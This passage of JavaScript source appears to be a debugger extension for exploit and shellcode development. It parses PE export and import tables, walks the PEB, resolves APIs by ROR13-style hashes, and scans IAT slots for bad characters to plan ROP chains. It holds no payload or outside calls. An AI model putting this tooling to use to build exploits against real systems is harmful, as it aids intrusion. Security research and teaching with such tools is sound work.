      return {
        exportDirectoryRva: headers.exportDirectoryRva,
        exportDirectoryVa: headers.exportDirectoryVa,
        exportDirectorySize: headers.exportDirectorySize,
        ordinalBase: readUint32LE(exportDir + BigInt(16)),
        numberOfFunctions: readUint32LE(exportDir + BigInt(20)),
        numberOfNames: readUint32LE(exportDir + BigInt(24)),
        addressOfFunctionsRva: readUint32LE(exportDir + BigInt(28)),
        addressOfNamesRva: readUint32LE(exportDir + BigInt(32)),
        addressOfNameOrdinalsRva: readUint32LE(exportDir + BigInt(36))
      };
    }
  };
  var ExportResolver = class {
    constructor(parser) {
      // parseExports reads the module's whole export table (many string reads). It is
      // called per import entry by nearestSymbol during iat_find, so without a cache
      // an all-modules scan re-reads kernel32/kernelbase exports tens of thousands of
      // times — minutes to hours. Cache per module base (a rebase changes the key).
      this.exportCache = /* @__PURE__ */ new Map();
      this.parser = parser;
    }
    cachedExports(module) {
      const key2 = module.base.toString();
      let cached = this.exportCache.get(key2);
      if (!cached) {
        cached = this.parser.parseExports(module);
        this.exportCache.set(key2, cached);
      }
      return cached;
    }
    enumerate(module, filter) {
      const entries = this.cachedExports(module);
      const needle = normalizeNeedle(filter);
      return entries.filter((entry) => {
        if (!needle) {
          return true;
        }
        return entry.name.toLowerCase().includes(needle);
      }).sort((a, b) => {
        const left = a.name || `~${a.ordinal.toString(16)}`;
        const right = b.name || `~${b.ordinal.toString(16)}`;
        return left.localeCompare(right);
      }).map((entry) => ({
        Ordinal: entry.ordinal.toString(),
        RVA: `0x${entry.rva.toString(16).toUpperCase().padStart(8, "0")}`,
        VA: toDmlAddress(entry.va, "u"),
        Name: entry.name || "<unnamed>"
      }));
    }
    resolve(module, symbol) {
      const needle = symbol.trim().toLowerCase();
      if (!needle) {
        return void 0;
      }
      return this.cachedExports(module).find((entry) => entry.name.toLowerCase() === needle);
    }
    getExports(module) {
      return this.cachedExports(module);
    }
    getExportDirectory(module) {
      return this.parser.parseExportDirectory(module);
    }
    findByOrdinalIndex(module, ordinalIndex) {
      if (ordinalIndex < 0) {
        return void 0;
      }
      const exportDir = this.parser.parseExportDirectory(module);
      if (!exportDir) {
        return void 0;
      }
      const targetOrdinal = exportDir.ordinalBase + ordinalIndex;
      return this.cachedExports(module).find((entry) => entry.ordinal === targetOrdinal);
    }
    isForwarded(module, entry) {
      const exportDir = this.parser.parseExportDirectory(module);
      if (!exportDir) {
        return { forwarded: false, target: "" };
      }
      const start = exportDir.exportDirectoryRva;
      const end = start + exportDir.exportDirectorySize;
      if (entry.rva >= start && entry.rva < end) {
        return {
          forwarded: true,
          target: readAsciiString2(module.base + BigInt(entry.rva), 512)
        };
      }
      return { forwarded: false, target: "" };
    }
    nearestSymbol(module, address) {
      const exportsList = this.cachedExports(module).filter((entry) => entry.name.length > 0).sort((a, b) => a.va < b.va ? -1 : 1);
      let nearest;
      for (const entry of exportsList) {
        if (entry.va > address) {
          break;
        }
        nearest = entry;
      }
      if (!nearest) {
        return void 0;
      }
      return { name: nearest.name, offset: address - nearest.va };
    }
  };
  var IATResolver = class {
    constructor(pointerSize, parser, exportResolver, modulesProvider) {
      this.pointerSize = pointerSize;
      this.parser = parser;
      this.exportResolver = exportResolver;
      this.modulesProvider = modulesProvider;
    }
    enumerateIat(owner) {
      const headers = this.parser.parseHeaders(owner);
      const importDirRva = this.readImportDirectoryRva(owner, headers.optionalHeaderMagic, headers.ntHeader);
      if (importDirRva === 0) {
        return [];
      }
      const modules = this.modulesProvider();
      const rows = [];
      const descriptors = this.readImportDescriptors(owner, importDirRva);
      const firstThunkBounds = descriptors.map((descriptor) => descriptor.firstThunk).filter((rva) => rva > 0).sort((left, right) => left - right);
      for (const descriptor of descriptors) {
        const { originalFirstThunk, nameRva, firstThunk } = descriptor;
        const nextFirstThunk = firstThunkBounds.find((rva) => rva > firstThunk);
        const iatEnd = nextFirstThunk ? owner.base + BigInt(nextFirstThunk) : void 0;
        if (firstThunk === 0) {
          continue;
        }
        const dllName = nameRva === 0 ? "<unknown>" : readAsciiString2(owner.base + BigInt(nameRva), 260);
        const expectedModule = this.findByDllName(modules, dllName);
        const intBaseRva = originalFirstThunk !== 0 ? originalFirstThunk : firstThunk;
        let intPtr = owner.base + BigInt(intBaseRva);
        let iatPtr = owner.base + BigInt(firstThunk);
        const maxThunks = 16384;
        for (let thunkIndex = 0; thunkIndex < maxThunks; thunkIndex += 1) {
          if (iatEnd !== void 0 && iatPtr >= iatEnd) {
            break;
          }
          const intValue = this.readThunk(intPtr);
          const iatValue = this.readThunk(iatPtr);
          if (intValue === BigInt(0) && iatValue === BigInt(0)) {
            break;
          }
          const target = iatValue;
          const actualModule = this.findContainingModule(modules, target);
          const nearest = actualModule ? this.exportResolver.nearestSymbol(actualModule, target) : void 0;
          const imported = this.parseImportedName(owner, intValue);
          rows.push({
            ownerModule: owner.name,
            importDll: dllName,
            symbol: this.displayImportedSymbol(imported, nearest, expectedModule, actualModule),
            ordinal: imported.ordinal,
            nameWarning: imported.warning,
            slot: iatPtr,
            target,
            expectedModule,
            actualModule,
            nearest,
            status: this.classifyStatus(target, expectedModule, actualModule)
          });
          intPtr += BigInt(this.pointerSize);
          iatPtr += BigInt(this.pointerSize);
        }
      }
      return rows;
    }
    readImportDescriptors(owner, importDirRva) {
      const descriptors = [];
      let descriptorAddress = owner.base + BigInt(importDirRva);
      const maxDescriptors = 4096;
      for (let index = 0; index < maxDescriptors; index += 1) {
        const originalFirstThunk = readUint32LE(descriptorAddress);
        const _timeDateStamp = readUint32LE(descriptorAddress + BigInt(4));
        const _forwarderChain = readUint32LE(descriptorAddress + BigInt(8));
        const nameRva = readUint32LE(descriptorAddress + BigInt(12));
        const firstThunk = readUint32LE(descriptorAddress + BigInt(16));
        if (originalFirstThunk === 0 && nameRva === 0 && firstThunk === 0) {
          break;
        }
        descriptors.push({ originalFirstThunk, nameRva, firstThunk, descriptorAddress });
        descriptorAddress += BigInt(20);
      }
      return descriptors;
    }
    classifyStatus(target, expected, actual) {
      if (target === BigInt(0)) {
        return "unresolved";
      }
      if (!this.isMapped(target)) {
        return "unmapped";
      }
      if (!actual) {
        return "unknown-module";
      }
      if (!this.isExecutable(actual, target)) {
        return "non-exec";
      }
      if (expected && expected.name.toLowerCase() !== actual.name.toLowerCase()) {
        return "outside-module";
      }
      return "ok";
    }
    isMapped(address) {
      if (address === BigInt(0)) {
        return false;
      }
      try {
        readMemory(address, 1);
        return true;
      } catch (_error) {
        return false;
      }
    }
    isExecutable(module, address) {
      try {
        const headers = this.parser.parseHeaders(module);
        const numberOfSections = readUint16LE(headers.ntHeader + BigInt(6));
        const sizeOfOptionalHeader = readUint16LE(headers.ntHeader + BigInt(20));
        let sectionHeader = headers.ntHeader + BigInt(24 + sizeOfOptionalHeader);
        const rva = address - module.base;
        const IMAGE_SCN_MEM_EXECUTE2 = 536870912;
        for (let i = 0; i < numberOfSections; i += 1) {
          const virtualSize = readUint32LE(sectionHeader + BigInt(8));
          const virtualAddress = readUint32LE(sectionHeader + BigInt(12));
          const characteristics = readUint32LE(sectionHeader + BigInt(36));
          const start = BigInt(virtualAddress);
          const end = start + BigInt(Math.max(virtualSize, 1));
          if (rva >= start && rva < end) {
            return (characteristics & IMAGE_SCN_MEM_EXECUTE2) !== 0;
          }
          sectionHeader += BigInt(40);
        }
      } catch (_error) {
        return false;
      }
      return false;
    }
    readImportDirectoryRva(owner, optionalMagic, ntHeader) {
      const optionalHeader = ntHeader + BigInt(24);
      const dataDirectoryOffset = optionalHeader + BigInt(optionalMagic === 523 ? 112 : 96);
      try {
        return readUint32LE(dataDirectoryOffset + BigInt(8));
      } catch (_error) {
        return 0;
      }
    }
    findContainingModule(modules, address) {
      return modules.find((module) => address >= module.base && address < module.end);
    }
    findByDllName(modules, name) {
      const needle = name.trim().toLowerCase();
      if (!needle) {
        return void 0;
      }
      const noExt = needle.endsWith(".dll") ? needle.slice(0, -4) : needle;
      return modules.find((module) => {
        const lower = module.name.toLowerCase();
        const lowerNoExt = lower.endsWith(".dll") ? lower.slice(0, -4) : lower;
        return lower === needle || lowerNoExt === noExt;
      });
    }
    displayImportedSymbol(imported, nearest, expected, actual) {
      if (!imported.name.startsWith("<")) {
        return imported.name;
      }
      if (expected && actual && expected.name.toLowerCase() !== actual.name.toLowerCase()) {
        return imported.name;
      }
      if (nearest && nearest.offset === BigInt(0)) {
        return nearest.name;
      }
      if (nearest) {
        return `${nearest.name}+0x${nearest.offset.toString(16).toUpperCase()}`;
      }
      return imported.name;
    }
    parseImportedName(owner, intValue) {
      if (intValue === BigInt(0)) {
        return { name: "<null>" };
      }
      const ordinalFlag = this.pointerSize === 8 ? BigInt("0x8000000000000000") : BigInt("0x80000000");
      if ((intValue & ordinalFlag) !== BigInt(0)) {
        return { name: "<ordinal>", ordinal: Number(intValue & BigInt(65535)) };
      }
      if (intValue < BigInt(256) || intValue >= owner.size) {
        return {
          name: "<invalid-name-rva>",
          warning: `Thunk value 0x${intValue.toString(16).toUpperCase()} is not an import-name RVA.`
        };
      }
      const byName = owner.base + intValue + BigInt(2);
      try {
        return { name: readAsciiString2(byName, 512) };
      } catch (error2) {
        return {
          name: "<unreadable-name>",
          warning: formatError(error2)
        };
      }
    }
    readThunk(address) {
      return this.pointerSize === 8 ? readPointer(address, 8) : BigInt(readUint32LE(address));
    }
  };
  var ShellcodeHelper = class {
    constructor() {
      this.pointerSize = getPointerSize();
      this.parser = new PEParser(this.pointerSize);
      this.exportResolver = new ExportResolver(this.parser);
      this.hashResolver = new HashResolver();
      this.iatResolver = new IATResolver(this.pointerSize, this.parser, this.exportResolver, () => this.readModules());
    }
    peb() {
      const pebAddress = this.getPebAddress();
      if (!pebAddress) {
        return this.errorRows("Unable to resolve PEB in current context.");
      }
      try {
        const ldrOffset = this.pointerSize === 8 ? 24 : 12;
        const processParametersOffset = this.pointerSize === 8 ? 32 : 16;
        const imageBaseOffset = this.pointerSize === 8 ? 16 : 8;
        const ldr = readPointer(pebAddress + BigInt(ldrOffset), this.pointerSize);
        const processParameters = readPointer(pebAddress + BigInt(processParametersOffset), this.pointerSize);
        const imageBase = readPointer(pebAddress + BigInt(imageBaseOffset), this.pointerSize);
        const beingDebugged = readMemory(pebAddress + BigInt(2), 1)[0] !== 0;
        return [
          { Field: "PEB", Value: toDmlAddress(pebAddress, "db") },
          { Field: "Ldr", Value: toDmlAddress(ldr, "db") },
          { Field: "ProcessParameters", Value: toDmlAddress(processParameters, "db") },
          { Field: "BeingDebugged", Value: beingDebugged ? "true" : "false" },
          { Field: "ImageBase", Value: toDmlAddress(imageBase, "db") }
        ];
      } catch (error2) {
        return this.errorRows(formatError(error2));
      }
    }
    modules() {
      return this.readModules().map((module) => ({
        Base: toDmlAddress(module.base, "db"),
        End: toDmlAddress(module.end, "db"),
        Size: `0x${module.size.toString(16).toUpperCase()}`,
        Name: module.name,
        Path: module.path
      }));
    }
    modulePages(moduleName) {
      const lookup = this.findModule(moduleName);
      if (lookup.kind !== "ok") {
        return this.lookupFailureRows(lookup);
      }
      const pageSize = BigInt(4096);
      const pages = lookup.module.size === BigInt(0) ? BigInt(0) : (lookup.module.size + pageSize - BigInt(1)) / pageSize;
      return [
        {
          Module: lookup.module.name,
          Base: toDmlAddress(lookup.module.base, "db"),
          End: toDmlAddress(lookup.module.end, "db"),
          Size: `0x${lookup.module.size.toString(16).toUpperCase()}`,
          PageSize: `0x${pageSize.toString(16).toUpperCase()}`,
          Pages: pages.toString()
        }
      ];
    }
    pageSummary(moduleName) {
      const lookup = this.findModule(moduleName);
      if (lookup.kind !== "ok") {
        return this.lookupFailureRows(lookup);
      }
      const summary = this.collectPageProtections(lookup.module);
      const pageSize = BigInt(4096);
      const totalPages = Array.from(summary.values()).reduce((sum, count) => sum + count, 0);
      const executablePages = Array.from(summary.entries()).reduce((sum, [protect, count]) => {
        return sum + (this.isExecutableProtect(protect) ? count : 0);
      }, 0);
      const rows = [
        {
          Module: lookup.module.name,
          Base: toDmlAddress(lookup.module.base, "db"),
          End: toDmlAddress(lookup.module.end, "db"),
          Size: `0x${lookup.module.size.toString(16).toUpperCase()}`,
          PageSize: `0x${pageSize.toString(16).toUpperCase()}`,
          TotalPages: totalPages.toString(),
          ExecutablePages: executablePages.toString()
        },
        {
          Protect: "TOTAL",
          Name: "TOTAL",
          Pages: totalPages.toString(),
          ExecutablePages: executablePages.toString()
        },
        ...[...summary.entries()].sort((left, right) => left[0] - right[0]).map(([protect, count]) => {
          const decoded = decodeProtectValue(protect);
          return {
            Protect: `0x${protect.toString(16).toUpperCase().padStart(2, "0")}`,
            Name: decoded.name,
            Pages: count.toString(),
            Executable: decoded.executable ? "yes" : "no",
            Writable: decoded.writable ? "yes" : "no"
          };
        })
      ];
      return rows;
    }
    base(name) {
      const lookup = this.findModule(name);
      if (lookup.kind === "ok") {
        return [{ Module: lookup.module.name, Base: toDmlAddress(lookup.module.base, "db") }];
      }
      if (lookup.kind === "ambiguous") {
        return this.moduleCandidatesRows(lookup.candidates);
      }
      return this.errorRows(`No module matches "${name}".`);
    }
    pe(name) {
      const lookup = this.findModule(name);
      if (lookup.kind !== "ok") {
        return this.lookupFailureRows(lookup);
      }
      try {
        return this.parser.formatHeaderRows(lookup.module);
      } catch (error2) {
        return this.errorRows(formatError(error2));
      }
    }
    exports(name, filter) {
      const lookup = this.findModule(name);
      if (lookup.kind !== "ok") {
        return this.lookupFailureRows(lookup);
      }
      try {
        const rows = this.exportResolver.enumerate(lookup.module, filter);
        if (rows.length === 0) {
          return this.errorRows("No exports matched the requested filter.");
        }
        return rows;
      } catch (error2) {
        return this.errorRows(formatError(error2));
      }
    }
    resolve(moduleName, symbol) {
      const lookup = this.findModule(moduleName);
      if (lookup.kind !== "ok") {
        return this.lookupFailureRows(lookup);
      }
      const entry = this.exportResolver.resolve(lookup.module, symbol);
      if (!entry) {
        return this.errorRows(`Symbol "${symbol}" was not found in ${lookup.module.name}.`);
      }
      return [
        {
          Module: lookup.module.name,
          Symbol: `${entry.name} (${lookup.module.name}!${entry.name})`,
          Address: toDmlAddress(entry.va, "u")
        }
      ];
    }
    hashes(moduleName, algorithm) {
      const lookup = this.findModule(moduleName);
      if (lookup.kind !== "ok") {
        return this.lookupFailureRows(lookup);
      }
      try {
        const exportsList = this.exportResolver.getExports(lookup.module);
        const rows = this.hashResolver.compute(exportsList, algorithm);
        if (rows.length === 0) {
          return this.errorRows("No named exports were found to hash.");
        }
        return rows;
      } catch (error2) {
        return this.errorRows(formatError(error2));
      }
    }
    hashresolve(moduleName, hashValue, algorithm = "ROR13") {
      const lookup = this.findModule(moduleName);
      if (lookup.kind !== "ok") {
        return this.lookupFailureRows(lookup);
      }
      const parsed = parseHashValue(hashValue);
      if (parsed === void 0) {
        return this.errorRows(`Invalid hash value "${String(hashValue)}".`);
      }
      try {
        for (const entry of this.exportResolver.getExports(lookup.module)) {
          if (!entry.name) {
            continue;
          }
          const hashHex = this.hashResolver.hashValue(entry.name, algorithm).Hash;
          const computed = parseInt(hashHex.replace(/^0x/i, ""), 16) >>> 0;
          if (computed === parsed) {
            const forward = this.exportResolver.isForwarded(lookup.module, entry);
            return [
              {
                Module: lookup.module.name,
                Algorithm: String(this.hashResolver.hashValue(entry.name, algorithm).Algorithm),
                Hash: `0x${parsed.toString(16).toUpperCase().padStart(8, "0")}`,
                Symbol: entry.name,
                Address: toDmlAddress(entry.va, "u"),
                Forwarded: forward.forwarded ? "true" : "false",
                ForwardTo: forward.target || ""
              }
            ];
          }
        }
        return this.errorRows(`No symbol matched hash 0x${parsed.toString(16).toUpperCase().padStart(8, "0")}.`);
      } catch (error2) {
        return this.errorRows(formatError(error2));
      }
    }
    exportdir(moduleName) {
      const lookup = this.findModule(moduleName);
      if (lookup.kind !== "ok") {
        return this.lookupFailureRows(lookup);
      }
      try {
        const info2 = this.exportResolver.getExportDirectory(lookup.module);
        if (!info2) {
          return this.errorRows(`Module ${lookup.module.name} has no export directory.`);
        }
        return [
          { Field: "Module", Value: lookup.module.name },
          { Field: "Base", Value: toDmlAddress(lookup.module.base, "db") },
          { Field: "Export RVA", Value: `0x${info2.exportDirectoryRva.toString(16).toUpperCase()}` },
          { Field: "Export VA", Value: toDmlAddress(info2.exportDirectoryVa, "db") },
          { Field: "AddressOfNames", Value: `0x${info2.addressOfNamesRva.toString(16).toUpperCase()}` },
          { Field: "NumberOfFunctions", Value: info2.numberOfFunctions.toString() },
          { Field: "NumberOfNames", Value: info2.numberOfNames.toString() },
          { Field: "AddressOfFunctions", Value: `0x${info2.addressOfFunctionsRva.toString(16).toUpperCase()}` },
          { Field: "AddressOfNameOrdinals", Value: `0x${info2.addressOfNameOrdinalsRva.toString(16).toUpperCase()}` }
        ];
      } catch (error2) {
        return this.errorRows(formatError(error2));
      }
    }
    export(moduleName, symbol) {
      const lookup = this.findModule(moduleName);
      if (lookup.kind !== "ok") {
        return this.lookupFailureRows(lookup);
      }
      const requested = symbol == null ? void 0 : symbol.trim();
      if (!requested) {
        return this.errorRows(`Symbol is required. Use sc.exports("${lookup.module.name}") to list exported functions.`);
      }
      try {
        const entry = this.exportResolver.resolve(lookup.module, requested);
        if (!entry) {
          return this.errorRows(`Symbol "${requested}" was not found in ${lookup.module.name}.`);
        }
        const exportDir = this.exportResolver.getExportDirectory(lookup.module);
        if (!exportDir) {
          return this.errorRows(`Module ${lookup.module.name} has no export directory.`);
        }
        const namesVa = lookup.module.base + BigInt(exportDir.addressOfNamesRva);
        const ordinalsVa = lookup.module.base + BigInt(exportDir.addressOfNameOrdinalsRva);
        let nameRva = 0;
        let ordinalIndex = entry.ordinal - exportDir.ordinalBase;
        for (let i = 0; i < exportDir.numberOfNames; i += 1) {
          const candidateNameRva = readUint32LE(namesVa + BigInt(i * 4));
          const candidateOrdinal = readUint16LE(ordinalsVa + BigInt(i * 2));
          const candidate = readAsciiString2(lookup.module.base + BigInt(candidateNameRva), 512);
          if (candidate.toLowerCase() === entry.name.toLowerCase()) {
            nameRva = candidateNameRva;
            ordinalIndex = candidateOrdinal;
            break;
          }
        }
        const forward = this.exportResolver.isForwarded(lookup.module, entry);
        return [
          { Property: "Name", Value: entry.name || "<unnamed>" },
          { Property: "Name RVA", Value: `0x${nameRva.toString(16).toUpperCase()}` },
          { Property: "Name VA", Value: toDmlAddress(lookup.module.base + BigInt(nameRva), "db") },
          { Property: "Ordinal Index", Value: ordinalIndex.toString() },
          { Property: "Ordinal", Value: entry.ordinal.toString() },
          { Property: "Function RVA", Value: `0x${entry.rva.toString(16).toUpperCase()}` },
          { Property: "Function VA", Value: toDmlAddress(entry.va, "u") },
          { Property: "Forwarded", Value: forward.forwarded ? "true" : "false" },
          { Property: "ForwardTo", Value: forward.target || "" }
        ];
      } catch (error2) {
        return this.errorRows(formatError(error2));
      }
    }
    exportat(moduleName, ordinalIndex) {
      const lookup = this.findModule(moduleName);
      if (lookup.kind !== "ok") {
        return this.lookupFailureRows(lookup);
      }
      try {
        const entry = this.exportResolver.findByOrdinalIndex(lookup.module, ordinalIndex);
        if (!entry) {
          return this.errorRows(`Ordinal index ${ordinalIndex} not found in ${lookup.module.name}.`);
        }
        const forward = this.exportResolver.isForwarded(lookup.module, entry);
        return [
          {
            Module: lookup.module.name,
            OrdinalIndex: ordinalIndex.toString(),
            Ordinal: entry.ordinal.toString(),
            Name: entry.name || "<unnamed>",
            RVA: `0x${entry.rva.toString(16).toUpperCase()}`,
            VA: toDmlAddress(entry.va, "u"),
            Forwarded: forward.forwarded ? "true" : "false",
            ForwardTo: forward.target || ""
          }
        ];
      } catch (error2) {
        return this.errorRows(formatError(error2));
      }
    }
    exportwalk(moduleName, symbol = "GetProcAddress", verbose = false) {
      const lookup = this.findModule(moduleName);
      if (lookup.kind !== "ok") {
        return this.lookupFailureRows(lookup);
      }
      try {
        const headers = this.parser.parseHeaders(lookup.module);
        const exportDir = this.exportResolver.getExportDirectory(lookup.module);
        if (!exportDir) {
          return this.errorRows(`Module ${lookup.module.name} has no export directory.`);
        }
        const namesVa = lookup.module.base + BigInt(exportDir.addressOfNamesRva);
        const ordinalsVa = lookup.module.base + BigInt(exportDir.addressOfNameOrdinalsRva);
        const functionsVa = lookup.module.base + BigInt(exportDir.addressOfFunctionsRva);
        const rows = [];
        let matchIndex = -1;
        let matchName = "";
        let ordinalIndex = -1;
        let functionRva = 0;
        for (let i = 0; i < exportDir.numberOfNames; i += 1) {
          const nameRva = readUint32LE(namesVa + BigInt(i * 4));
          const name = readAsciiString2(lookup.module.base + BigInt(nameRva), 512);
          if (verbose) {
            rows.push({ Step: "Walk", Value: `${i}: ${name}` });
          }
          if (name.toLowerCase() === symbol.trim().toLowerCase()) {
            matchIndex = i;
            matchName = name;
            ordinalIndex = readUint16LE(ordinalsVa + BigInt(i * 2));
            functionRva = readUint32LE(functionsVa + BigInt(ordinalIndex * 4));
            break;
          }
        }
        const summary = [
          { Step: "Resolving", Value: symbol },
          { Step: "[1] Module base", Value: toDmlAddress(lookup.module.base, "db") },
          { Step: "[2] DOS header", Value: toDmlAddress(headers.dosHeader, "db") },
          { Step: "[3] DOS.e_lfanew", Value: `0x${headers.eLfanew.toString(16).toUpperCase()}` },
          { Step: "[4] NT header", Value: toDmlAddress(headers.ntHeader, "db") },
          { Step: "[5] Export directory", Value: toDmlAddress(exportDir.exportDirectoryVa, "db") },
          { Step: "[6] AddressOfNames", Value: toDmlAddress(namesVa, "db") },
          { Step: "[7] AddressOfNameOrdinals", Value: toDmlAddress(ordinalsVa, "db") },
          { Step: "[8] AddressOfFunctions", Value: toDmlAddress(functionsVa, "db") }
        ];
        if (matchIndex < 0) {
          summary.push({ Step: "[9] Match", Value: "not found" });
          return summary.concat(verbose ? rows : []);
        }
        const finalVa = lookup.module.base + BigInt(functionRva);
        const matchedEntry = this.exportResolver.resolve(lookup.module, matchName);
        const forward = matchedEntry ? this.exportResolver.isForwarded(lookup.module, matchedEntry) : { forwarded: false, target: "" };
        summary.push(
          { Step: "[9] Match index", Value: `${matchIndex}: ${matchName}` },
          { Step: "[10] Ordinal index", Value: ordinalIndex.toString() },
          { Step: "[11] Function RVA", Value: `0x${functionRva.toString(16).toUpperCase()}` },
          { Step: "[12] Final VA", Value: toDmlAddress(finalVa, "u") },
          { Step: "[13] Forwarded", Value: forward.forwarded ? `true (${forward.target})` : "false" }
        );
        return summary.concat(verbose ? rows : []);
      } catch (error2) {
        return this.errorRows(formatError(error2));
      }
    }
    hash(name, algorithm = "ROR13") {
      const input = name.trim();
      if (!input) {
        return this.errorRows("Input string is required.");
      }
      try {
        return [this.hashResolver.hashValue(input, algorithm)];
      } catch (error2) {
        return this.errorRows(formatError(error2));
      }
    }
    algorithms() {
      return this.hashResolver.listAlgorithms();
    }
    iat(moduleName, filter) {
      const lookup = moduleName ? this.findModule(moduleName) : this.findMainModule();
      if (lookup.kind !== "ok") {
        return this.lookupFailureRows(lookup);
      }
      try {
        const needle = filter == null ? void 0 : filter.trim().toLowerCase();
        const rows = this.iatResolver.enumerateIat(lookup.module).filter((entry) => {
          if (!needle) return true;
          return entry.symbol.toLowerCase().includes(needle) || entry.importDll.toLowerCase().includes(needle);
        }).map((entry) => {
          var _a;
          return {
            Owner: toDmlModule(entry.ownerModule),
            DLL: toDmlModule(entry.importDll),
            Symbol: toDmlSymbol(entry.importDll, entry.symbol),
            Ordinal: entry.ordinal ? entry.ordinal.toString() : "",
            Slot: toDmlAddress(entry.slot, "dps"),
            Target: toDmlAddress(entry.target, "u"),
            Module: entry.actualModule ? toDmlModule(entry.actualModule.name) : "unknown",
            "Symbol+Offset": entry.nearest ? toDmlText(`${entry.nearest.name}+0x${entry.nearest.offset.toString(16).toUpperCase()}`, `u ${formatAddress(entry.target, this.pointerSize)}`) : "",
            Status: entry.status,
            Note: (_a = entry.nameWarning) != null ? _a : ""
          };
        });
        if (rows.length === 0) {
          return this.errorRows(filter ? `No IAT entries in ${lookup.module.name} matched "${filter}".` : `No IAT entries found for ${lookup.module.name}.`);
        }
        return rows;
      } catch (error2) {
        return this.errorRows(formatError(error2));
      }
    }
    iat_find(symbol) {
      var _a;
      const needle = symbol.trim().toLowerCase();
      if (!needle) {
        return this.errorRows("Symbol substring is required.");
      }
      const rows = [];
      for (const module of this.readModules()) {
        try {
          const entries = this.iatResolver.enumerateIat(module);
          for (const entry of entries) {
            if (entry.symbol.toLowerCase().includes(needle)) {
              rows.push({
                Owner: toDmlModule(entry.ownerModule),
                DLL: toDmlModule(entry.importDll),
                Symbol: toDmlSymbol(entry.importDll, entry.symbol),
                Slot: toDmlAddress(entry.slot, "dps"),
                Target: toDmlAddress(entry.target, "u"),
                Module: entry.actualModule ? toDmlModule(entry.actualModule.name) : "unknown",
                Status: entry.status,
                Note: (_a = entry.nameWarning) != null ? _a : ""
              });
            }
          }
        } catch (_error) {
        }
      }
      if (rows.length === 0) {
        return this.errorRows(`No IAT entries matched "${symbol}".`);
      }
      return rows;
    }
    iat_scan(badchars = []) {
      const badSet = new Set(badchars.map((b) => b & 255));
      const addressIsSafe = (addr) => {
        if (badSet.size === 0) return true;
        const word = Number(addr & BigInt(4294967295)) >>> 0;
        for (let shift = 0; shift < 32; shift += 8) {
          if (badSet.has(word >>> shift & 255)) return false;
        }
        return true;
      };
      const rows = [];
      for (const module of this.readModules()) {
        try {
          const entries = this.iatResolver.enumerateIat(module);
          for (const entry of entries) {
            const slotSafe = addressIsSafe(entry.slot);
            rows.push({
              Owner: toDmlModule(entry.ownerModule),
              DLL: toDmlModule(entry.importDll),
              Symbol: toDmlSymbol(entry.importDll, entry.symbol),
              Slot: toDmlAddress(entry.slot, "dps"),
              Target: toDmlAddress(entry.target, "u"),
              SlotSafe: slotSafe ? "yes" : "NO",
              Status: entry.status
            });
          }
        } catch (_error) {
        }
      }
      if (rows.length === 0) {
        return this.errorRows("No IAT entries found across any loaded module.");
      }
      return rows;
    }
    iat_ptr(moduleName, symbol) {
      var _a;
      const lookup = this.findModule(moduleName);
      if (lookup.kind !== "ok") {
        return this.lookupFailureRows(lookup);
      }
      const needle = symbol.trim().toLowerCase();
      if (!needle) {
        return this.errorRows("Symbol is required.");
      }
      try {
        const match = this.iatResolver.enumerateIat(lookup.module).find((entry) => entry.symbol.toLowerCase() === needle || entry.symbol.toLowerCase().includes(needle));
        if (!match) {
          return this.errorRows(`No IAT slot found for "${symbol}" in ${lookup.module.name}.`);
        }
        return [
          {
            slot: toDmlAddress(match.slot, "dps"),
            target: toDmlAddress(match.target, "u"),
            module: match.actualModule ? toDmlModule(match.actualModule.name) : "unknown",
            symbol: toDmlSymbol(match.importDll, match.symbol),
            status: match.status,
            note: (_a = match.nameWarning) != null ? _a : ""
          }
        ];
      } catch (error2) {
        return this.errorRows(formatError(error2));
      }
    }
    /** Capture a read-only, stopped-debugger snapshot for rop.api_plan. */
    apiPlan(targetSpec, badchars = []) {
      const parsed = parseApiSpec(targetSpec);
      if (!parsed) return { candidates: [], error: 'Target must be "Symbol" or "MODULE!Symbol".' };
      try {
        const modules = this.readModules();
        const targetModules = parsed.module ? modules.filter((module) => moduleNameMatches(module.name, parsed.module)) : modules.filter((module) => this.exportResolver.resolve(module, parsed.symbol) !== void 0);
        if (targetModules.length === 0) return { candidates: [], error: `No loaded export matches ${targetSpec}.` };
        if (targetModules.length > 1) {
          return { candidates: [], error: `Target ${parsed.symbol} is exported by multiple modules; specify MODULE!${parsed.symbol}.` };
        }
        const targetModule = targetModules[0];
        const targetExport = this.exportResolver.resolve(targetModule, parsed.symbol);
        if (!targetExport) return { candidates: [], error: `No export ${parsed.symbol} in ${targetModule.name}.` };
        const forward = this.exportResolver.isForwarded(targetModule, targetExport);
        if (forward.forwarded) {
          return { candidates: [], error: `${targetModule.name}!${parsed.symbol} is forwarded to ${forward.target}; forwarded target resolution is not yet implemented.` };
        }
        const headers = this.parser.parseHeaders(targetModule);
        const imports = modules.flatMap((owner) => {
          try {
            const ownerHeaders = this.parser.parseHeaders(owner);
            return this.iatResolver.enumerateIat(owner).map((entry) => {
              var _a, _b, _c, _d;
              return {
                ownerModule: owner.name,
                ownerBase: owner.base,
                ownerImageBase: ownerHeaders.imageBase,
                slot: entry.slot,
                pointer: entry.target,
                actualModule: (_a = entry.actualModule) == null ? void 0 : _a.name,
                actualModuleBase: (_b = entry.actualModule) == null ? void 0 : _b.base,
                importedSymbol: entry.symbol,
                nearestSymbol: (_c = entry.nearest) == null ? void 0 : _c.name,
                nearestOffset: (_d = entry.nearest) == null ? void 0 : _d.offset
              };
            });
          } catch (_error) {
            return [];
          }
        });
        const target = { module: targetModule.name, symbol: targetExport.name, address: targetExport.va, exportRva: targetExport.rva };
        return {
          target,
          candidates: planApiResolution(target, imports, badchars),
          targetIdentity: {
            name: targetModule.name,
            path: targetModule.path,
            base: targetModule.base,
            imageBase: headers.imageBase,
            sizeOfImage: headers.sizeOfImage,
            timeDateStamp: headers.timeDateStamp,
            hash: "not-collected"
          }
        };
      } catch (error2) {
        return { candidates: [], error: formatError(error2) };
      }
    }
    findModule(name) {
      const needle = normalizeNeedle(name);
      if (!needle) {
        return { kind: "not_found", name };
      }
      const modules = this.readModules();
      const scored = modules.map((module) => {
        const basename = module.name.toLowerCase();
        const basenameNoExt = basename.endsWith(".dll") ? basename.slice(0, -4) : basename;
        const fullPath = module.path.toLowerCase();
        if (basename === needle || basenameNoExt === needle) {
          return { module, score: 0 };
        }
        if (basename.startsWith(needle) || basenameNoExt.startsWith(needle)) {
          return { module, score: 1 };
        }
        if (basename.includes(needle) || basenameNoExt.includes(needle)) {
          return { module, score: 2 };
        }
        if (fullPath.includes(needle)) {
          return { module, score: 3 };
        }
        return void 0;
      }).filter((entry) => entry !== void 0);
      if (scored.length === 0) {
